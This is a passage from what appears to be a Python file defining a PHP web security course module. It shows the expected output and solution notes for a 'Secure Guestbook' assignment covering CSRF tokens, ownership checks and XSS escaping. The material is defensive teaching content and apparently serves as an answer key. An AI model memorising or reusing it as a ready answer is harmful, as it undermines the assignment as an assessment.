lena wrong password: 401 invalid name or password
lena login: 200 logged in
omar login: 200 logged in
lena posts: 201 message #1
omar posts: 201 message #2
forged post (no token): 403 forbidden
empty post: 422 message must be 1-500 characters
lena deletes #2: 403 not your message
lena uses omar token: 403 forbidden
omar deletes #9: 404 not found
omar deletes #1: 200 deleted
lena posts again: 201 message #3
<ul>
  <li>#2 <strong>omar</strong>: Meeting on Friday, don&#039;t forget.</li>
  <li>#3 <strong>lena</strong>: Sorry, plain text only now.</li>
</ul>
""",
        r"""
- `INSERT OR IGNORE` (SQLite syntax) plus `rowCount()` turns the `UNIQUE` constraint into a `409` answer
  without a race between a SELECT and an INSERT. With MySQL you would catch the duplicate-key `PDOException`.
- `login()` replaces the whole session array, which is what `session_regenerate_id(true)` plus a fresh
  `$_SESSION` achieve in a real request, and creates the CSRF token.
- `requireUser()` checks login state and the token in one place, so `post()` and `delete()` cannot forget either.
  Lena sending Omar's token fails because it does not match her session.
- `delete()` loads the message's owner and the caller's role with one prepared query; a missing message is a
  `404`, someone else's message a `403` unless the caller is a moderator.
- `render()` escapes names and bodies. Message #1 (with the script) was deleted by the moderator; the apostrophe
  in message #2 shows the escaping (`&#039;`).
""",
    ),
)

ASSIGNMENT_LESSON = L("Authentication and Security Assignment: Secure Guestbook", 120, ASSIGN_BODY,
                      assignment=ASSIGNMENT)

MODULE = MOD(
    "Authentication and Web Security",
    "Store passwords safely, log users in and keep them logged in, decide what each user may do, and defend "
    "PHP applications against XSS, CSRF, SQL injection, unsafe uploads and misconfiguration.",
    [LESSON1, LESSON2, LESSON3, LESSON4],
    PRACTICE, QUIZ_LESSON, ASSIGNMENT_LESSON,
    concepts_title="Authentication and Security Concepts",
    concepts_desc="Password hashing, login, sessions, authorisation, XSS, CSRF, SQL injection and secure configuration.",
)
